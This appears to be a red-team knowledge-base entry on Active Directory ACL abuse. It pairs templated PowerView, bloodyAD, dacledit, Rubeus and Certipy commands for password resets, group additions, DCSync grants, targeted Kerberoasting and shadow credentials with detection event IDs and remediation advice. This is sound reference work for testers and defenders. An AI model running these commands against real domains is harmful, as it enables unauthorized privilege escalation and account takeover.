---
id: AD-ACL-ABUSE
title: "AD Object ACL Abuse (GenericAll / WriteDACL / GenericWrite)"
category: active-directory
attack: ["T1098", "T1098.007", "T1484.001"]
platforms: ["windows", "linux", "ad"]
tags: ["acl", "dacl", "privesc", "powerview"]
tools: ["powerview", "impacket", "bloodyad", "certipy"]
risk: medium
---
# AD Object ACL Abuse (GenericAll / WriteDACL / GenericWrite)

> **ATT&CK:** T1098, T1098.007, T1484.001 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** medium

## Overview

Misconfigured DACLs on AD objects grant low-privileged principals rights like GenericAll, GenericWrite, WriteDACL, WriteOwner, or ForceChangePassword over users, groups, computers, GPOs, or the domain head. Attackers abuse these to reset passwords, add themselves to privileged groups, set a target's SPN for targeted Kerberoasting, write shadow credentials (msDS-KeyCredentialLink), or grant themselves DCSync rights. BloodHound surfaces these as outbound control edges, making ACL abuse one of the most common privilege-escalation paths in real AD.

## Commands

```bash
# PowerView: abuse ForceChangePassword/GenericAll to reset a target user's password.
Set-DomainUserPassword -Identity <TARGET_USER> -AccountPassword (ConvertTo-SecureString '<NEWPASS>' -AsPlainText -Force)
# Abuse GenericAll/GenericWrite on a group to add yourself to it.
Add-DomainGroupMember -Identity '<PRIV_GROUP>' -Members <USER>
# Linux: reset a password via bloodyAD (also: add groupMember <GROUP> <USER>).
bloodyAD -u <USER> -p '<PASSWORD>' -d <DOMAIN> --host <DC_IP> set password <TARGET_USER> '<NEWPASS>'
# Abuse WriteDACL on the domain head to grant yourself DCSync rights.
dacledit.py -action write -rights DCSync -principal <USER> -target-dn '<DOMAIN_DN>' <DOMAIN>/<USER>:'<PASSWORD>' -dc-ip <DC_IP>
# GenericWrite -> set a temporary SPN for targeted Kerberoasting, then remove it.
Set-DomainObject -Identity <TARGET_USER> -Set @{serviceprincipalname='fake/svc'} ; Rubeus.exe kerberoast /user:<TARGET_USER>
# GenericWrite on a computer -> write msDS-KeyCredentialLink (shadow credentials) and recover its NT hash.
certipy shadow auto -u <USER>@<DOMAIN> -p '<PASSWORD>' -account <TARGET_COMPUTER>$ -dc-ip <DC_IP>
```

## Detection & OPSEC

Each abuse leaves a distinct DC audit trail — password resets by another principal (4724 'attempt to reset password' / 4738 user changed), group membership additions (4728/4732/4756), ACL/security-descriptor modifications (5136 'directory service object modified', requires the object-level SACL), and SPN or msDS-KeyCredentialLink writes (5136 on the attribute). Granting DCSync via WriteDACL shows as a 5136 change to the domain head's nTSecurityDescriptor. A low-privileged account suddenly resetting a privileged user's password or editing a privileged group is high-signal. Shadow-credential writes are followed by a PKINIT TGT request (4768) for the target — an unusual pairing.

## Remediation

Audit and remediate dangerous ACLs using BloodHound and periodic Get-Acl / Get-DomainObjectAcl reviews; remove non-tier-appropriate GenericAll/WriteDACL/WriteOwner/GenericWrite grants, especially on privileged users, groups, computers, GPOs and the domain head. Enable object-level auditing (SACLs) so 5136/4738/4728 fire, and alert on security-descriptor changes to Tier 0 objects and on unexpected password resets or group additions. Set ms-DS-MachineAccountQuota to 0 and restrict who can write computer attributes to cut off shadow-credential and RBCD paths. Protect privileged accounts with the Protected Users group and AdminSDHolder, and apply the tiered administration model.

## References

- https://attack.mitre.org/techniques/T1098/
- https://www.thehacker.recipes/ad/movement/dacl
- https://bloodhound.specterops.io/resources/edges/overview

